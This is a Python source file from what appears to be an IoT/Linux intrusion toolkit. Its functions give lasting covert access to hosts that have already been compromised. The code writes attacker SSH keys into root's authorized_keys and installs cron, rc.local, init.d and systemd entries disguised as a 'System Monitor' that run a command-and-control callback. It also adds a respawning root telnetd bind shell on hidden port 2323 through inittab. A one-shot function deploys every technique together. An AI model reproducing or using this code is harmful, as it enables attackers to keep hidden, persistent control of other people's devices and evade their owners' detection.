"""
persistence.py — consolidates inject_key*.py + inject_ssh.py and adds
several persistence techniques for compromised IoT/Linux hosts.

All functions take an already-owned host (ip + creds + telnet/ssh port)
and execute commands via telnet_client.execute_command (or paramiko if
available). Each successful action is logged to scan_log.

Techniques implemented:
  - SSH authorized_keys injection (4 fallback strategies: heredoc, base64,
    python -c, echo-pipe)
  - cron @reboot persistence
  - /etc/rc.local
  - /etc/init.d/<name> + update-rc.d / chkconfig
  - systemd .service unit
  - busybox/inittab telnetd respawn (cameras/IoT)
  - Hidden bind-shell dropper

Public API:
    inject_ssh_key(ip, pubkey, user='root', pwd='hack123', port=23,
                   strategy='auto') -> dict
    install_cron(ip, command, schedule='@reboot', ...) -> dict
    install_rc_local(ip, command, ...) -> dict
    install_initd(ip, command, name='netmon', ...) -> dict
    install_systemd(ip, command, name='netmon', ...) -> dict
    install_inittab_telnetd(ip, port=2323, ...) -> dict
    deploy_full(ip, pubkey, c2_callback=None, ...) -> dict   # one-shot stack
"""
from __future__ import annotations

import base64
import shlex
import time
from datetime import datetime

from telnet_client import execute_command as _t_exec
from database import log_scan, add_shell

try:
    import paramiko  # type: ignore
    HAS_PARAMIKO = True
except Exception:
    HAS_PARAMIKO = False


# ---------------- Low-level exec wrapper ----------------
def _exec(ip, cmd, user, pwd, port, prefer='telnet', timeout=15):
    """Execute a single command on a remote box. Returns stdout-ish text."""
    if prefer == 'ssh' and HAS_PARAMIKO:
        try:
            cli = paramiko.SSHClient()
            cli.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            cli.connect(ip, port=port if port != 23 else 22,
                        username=user, password=pwd, timeout=timeout,
                        allow_agent=False, look_for_keys=False)
            _, stdout, stderr = cli.exec_command(cmd, timeout=timeout)
            out = stdout.read().decode('utf-8', errors='replace') + \
                  stderr.read().decode('utf-8', errors='replace')
            cli.close()
            return out
        except Exception as e:
            return f'ERROR(ssh): {e}'
    return _t_exec(ip, cmd, user, pwd, port)


def _ok(text):
    """Heuristic success check on remote command output."""
    if not text:
        return True
    bad = ('permission denied', 'not found', 'cannot create', 'read-only',
           'no such file', 'login incorrect', 'error:', 'invalid argument')
    low = text.lower()
    return not any(b in low for b in bad)


# ============================================================
#                    SSH KEY INJECTION
# ============================================================
SSH_PATHS = ('/root/.ssh/authorized_keys', '/home/admin/.ssh/authorized_keys')


def inject_ssh_key(ip, pubkey, user='root', pwd='hack123', port=23,
                   strategy='auto', target_path='/root/.ssh/authorized_keys',
                   prefer='telnet'):
    """
    Plant an SSH public key on the remote host.
    strategy ∈ {'auto', 'heredoc', 'base64', 'python', 'echo'}
    """
    pubkey = pubkey.strip()
    if not pubkey:
        return {'ok': False, 'error': 'empty pubkey'}

    ssh_dir = target_path.rsplit('/', 1)[0]
    pre = f'mkdir -p {ssh_dir} 2>/dev/null; chmod 700 {ssh_dir} 2>/dev/null'
    _exec(ip, pre, user, pwd, port, prefer=prefer)

    strategies = [strategy] if strategy != 'auto' \
                 else ['base64', 'python', 'echo', 'heredoc']

    last_err = ''
    for strat in strategies:
        try:
            if strat == 'base64':
                b64 = base64.b64encode(pubkey.encode()).decode()
                cmd = f'echo {b64} | base64 -d > {target_path}'
            elif strat == 'python':
                esc = pubkey.replace("'", "'\\''")
                cmd = (f'python -c "open(\'{target_path}\',\'w\').write(\'{esc}\')"'
                       ' 2>/dev/null || '
                       f'python3 -c "open(\'{target_path}\',\'w\').write(\'{esc}\')"')
            elif strat == 'heredoc':
                cmd = f"cat > {target_path} << 'EOF'\n{pubkey}\nEOF"
            else:  # echo
                esc = pubkey.replace('"', '\\"')
                cmd = f'echo "{esc}" > {target_path}'

            out = _exec(ip, cmd, user, pwd, port, prefer=prefer, timeout=18)
            _exec(ip, f'chmod 600 {target_path} 2>/dev/null', user, pwd, port, prefer=prefer)
            verify = _exec(ip, f'cat {target_path}', user, pwd, port, prefer=prefer)

            if pubkey.split()[1][:30] in (verify or ''):
                log_scan('persistence', ip, f'ssh_key/{strat}',
                         f'wrote {target_path}', 1)
                add_shell(ip=ip, port=22, shell_type='ssh-persist',
                          listener_port=22, protocol='tcp',
                          notes=f'key planted via {strat}')
                return {'ok': True, 'strategy': strat,
                        'path': target_path,
                        'evidence': verify[:200]}
            last_err = f'{strat}: verify failed'
        except Exception as e:
            last_err = f'{strat}: {e}'

    log_scan('persistence', ip, 'ssh_key', last_err, 0)
    return {'ok': False, 'error': last_err}


# ============================================================
#                          CRON
# ============================================================
def install_cron(ip, command, schedule='@reboot', user='root', pwd='hack123',
                 port=23, target_user='root', prefer='telnet'):
    """Append a cron job to root's crontab. Falls back to /etc/cron.d/ on busybox."""
    line = f'{schedule} {command}'.replace('\n', ' ')

    # Try crontab -l first
    cur = _exec(ip, f'crontab -u {target_user} -l 2>/dev/null', user, pwd, port, prefer=prefer)
    if 'no crontab' in (cur or '').lower():
        cur = ''
    if line in (cur or ''):
        log_scan('persistence', ip, 'cron', 'already present', 1)
        return {'ok': True, 'note': 'already present'}

    new = (cur.rstrip() + '\n' + line + '\n').lstrip('\n')
    b64 = base64.b64encode(new.encode()).decode()
    cmd = (f'(echo {b64} | base64 -d | crontab -u {target_user} -) '
           f'|| (mkdir -p /etc/cron.d && echo "{line.replace(chr(34), chr(39))} {target_user}" '
           f'> /etc/cron.d/sysmon)')
    out = _exec(ip, cmd, user, pwd, port, prefer=prefer, timeout=12)
    verify = _exec(ip, f'crontab -u {target_user} -l 2>/dev/null; '
                       f'cat /etc/cron.d/sysmon 2>/dev/null',
                   user, pwd, port, prefer=prefer)
    ok = command.split()[0] in (verify or '')
    log_scan('persistence', ip, 'cron', verify[:200] if verify else out[:200], int(ok))
    return {'ok': ok, 'evidence': (verify or out)[:300]}


# ============================================================
#                       /etc/rc.local
# ============================================================
def install_rc_local(ip, command, user='root', pwd='hack123', port=23, prefer='telnet'):
    cmd = (f'F=/etc/rc.local; touch $F; chmod +x $F; '
           f'grep -qF {shlex.quote(command)} $F || '
           f'(sed -i "/^exit 0/i {command}" $F 2>/dev/null || echo {shlex.quote(command)} >> $F)')
    out = _exec(ip, cmd, user, pwd, port, prefer=prefer, timeout=10)
    verify = _exec(ip, 'cat /etc/rc.local 2>/dev/null', user, pwd, port, prefer=prefer)
    ok = command.split()[0] in (verify or '')
    log_scan('persistence', ip, 'rc.local', verify[:200] if verify else out[:200], int(ok))
    return {'ok': ok, 'evidence': (verify or out)[:300]}


# ============================================================
#                    /etc/init.d/<name>
# ============================================================
INITD_TPL = """#!/bin/sh
### BEGIN INIT INFO
# Provides:          {name}
# Required-Start:    $network $remote_fs
# Required-Stop:     $network $remote_fs
# Default-Start:     2 3 4 5
# Default-Stop:      0 1 6
# Short-Description: System monitor
### END INIT INFO
case "$1" in
  start) {cmd} & ;;
  stop) pkill -f "{tag}" ;;
  *) echo "usage: $0 {{start|stop}}" ;;
esac
exit 0
"""


def install_initd(ip, command, name='sysmon', user='root', pwd='hack123',
                  port=23, prefer='telnet'):
    script = INITD_TPL.format(name=name, cmd=command, tag=command.split()[0])
    b64 = base64.b64encode(script.encode()).decode()
    path = f'/etc/init.d/{name}'
    cmd = (f'echo {b64} | base64 -d > {path} && chmod +x {path} && '
           f'(update-rc.d {name} defaults 2>/dev/null || '
           f'chkconfig --add {name} 2>/dev/null || '
           f'ln -sf {path} /etc/rc3.d/S99{name} 2>/dev/null)')
    out = _exec(ip, cmd, user, pwd, port, prefer=prefer, timeout=15)
    verify = _exec(ip, f'ls -la {path} /etc/rc*.d/*{name}* 2>/dev/null',
                   user, pwd, port, prefer=prefer)
    ok = name in (verify or '')
    log_scan('persistence', ip, 'init.d', verify[:200] if verify else out[:200], int(ok))
    return {'ok': ok, 'path': path, 'evidence': (verify or out)[:300]}


# ============================================================
#                       systemd unit
# ============================================================
SYSTEMD_TPL = """[Unit]
Description=System Monitor
After=network.target

[Service]
Type=simple
ExecStart={cmd}
Restart=always
RestartSec=30

[Install]
WantedBy=multi-user.target
"""


def install_systemd(ip, command, name='sysmon', user='root', pwd='hack123',
                    port=23, prefer='telnet'):
    unit = SYSTEMD_TPL.format(cmd=command)
    b64 = base64.b64encode(unit.encode()).decode()
    path = f'/etc/systemd/system/{name}.service'
    cmd = (f'echo {b64} | base64 -d > {path} && '
           f'systemctl daemon-reload && '
           f'systemctl enable {name} && systemctl start {name}')
    out = _exec(ip, cmd, user, pwd, port, prefer=prefer, timeout=18)
    verify = _exec(ip, f'systemctl is-enabled {name} 2>/dev/null; '
                       f'systemctl is-active {name} 2>/dev/null',
                   user, pwd, port, prefer=prefer)
    ok = 'enabled' in (verify or '').lower()
    log_scan('persistence', ip, 'systemd', verify[:200] if verify else out[:200], int(ok))
    return {'ok': ok, 'path': path, 'evidence': (verify or out)[:300]}


# ============================================================
#               /etc/inittab telnetd respawn (IoT)
# ============================================================
def install_inittab_telnetd(ip, port=2323, user='root', pwd='hack123',
                            telnet_port=23, prefer='telnet'):
    """Add a respawning telnetd on a hidden port. Persists on busybox cameras."""
    line = f'::respawn:/usr/sbin/telnetd -F -p {port} -l /bin/sh'
    cmd = (f'grep -qF "telnetd -F -p {port}" /etc/inittab || '
           f'echo "{line}" >> /etc/inittab; '
           f'kill -HUP 1 2>/dev/null')
    out = _exec(ip, cmd, user, pwd, port=telnet_port, prefer=prefer, timeout=10)
    verify = _exec(ip, 'cat /etc/inittab 2>/dev/null',
                   user, pwd, port=telnet_port, prefer=prefer)
    ok = f'telnetd -F -p {port}' in (verify or '')
    if ok:
        add_shell(ip=ip, port=port, shell_type='telnetd-bind',
                  listener_port=port, protocol='tcp', notes='inittab respawn')
    log_scan('persistence', ip, 'inittab_telnetd', verify[:200] if verify else out[:200], int(ok))
    return {'ok': ok, 'bind_port': port, 'evidence': (verify or out)[:300]}


# ============================================================
#                   ONE-SHOT FULL DEPLOY
# ============================================================
def deploy_full(ip, pubkey, c2_callback=None, user='root', pwd='hack123',
                port=23, prefer='telnet'):
    """
    Plant every persistence we have. Returns a dict per technique.
    `c2_callback` is the command that will be run by cron/init/systemd.
    """
    callback = c2_callback or 'true'
    results = {'ip': ip, 'started': datetime.now().isoformat()}
    results['ssh_key']      = inject_ssh_key(ip, pubkey, user, pwd, port, prefer=prefer)
    results['cron']         = install_cron(ip, callback, '@reboot', user, pwd, port, prefer=prefer)
    results['rc_local']     = install_rc_local(ip, callback, user, pwd, port, prefer=prefer)
    results['initd']        = install_initd(ip, callback, 'sysmon', user, pwd, port, prefer=prefer)
    results['systemd']      = install_systemd(ip, callback, 'sysmon', user, pwd, port, prefer=prefer)
    results['inittab']      = install_inittab_telnetd(ip, 2323, user, pwd, port, prefer=prefer)
    results['completed']    = datetime.now().isoformat()
    succ = sum(1 for k, v in results.items() if isinstance(v, dict) and v.get('ok'))
    results['success_count'] = succ
    log_scan('persistence', ip, 'deploy_full',
             f'{succ}/6 techniques succeeded', 1 if succ else 0)
    return results


if __name__ == '__main__':
    import sys
    if len(sys.argv) < 3:
        print('usage: persistence.py <ip> <pubkey-file> [user] [pwd] [port]')
        sys.exit(1)
    pk = open(sys.argv[2]).read().strip()
    args = sys.argv[3:]
    user = args[0] if len(args) > 0 else 'root'
    pwd  = args[1] if len(args) > 1 else 'hack123'
    port = int(args[2]) if len(args) > 2 else 23
    print(deploy_full(sys.argv[1], pk, user=user, pwd=pwd, port=port))
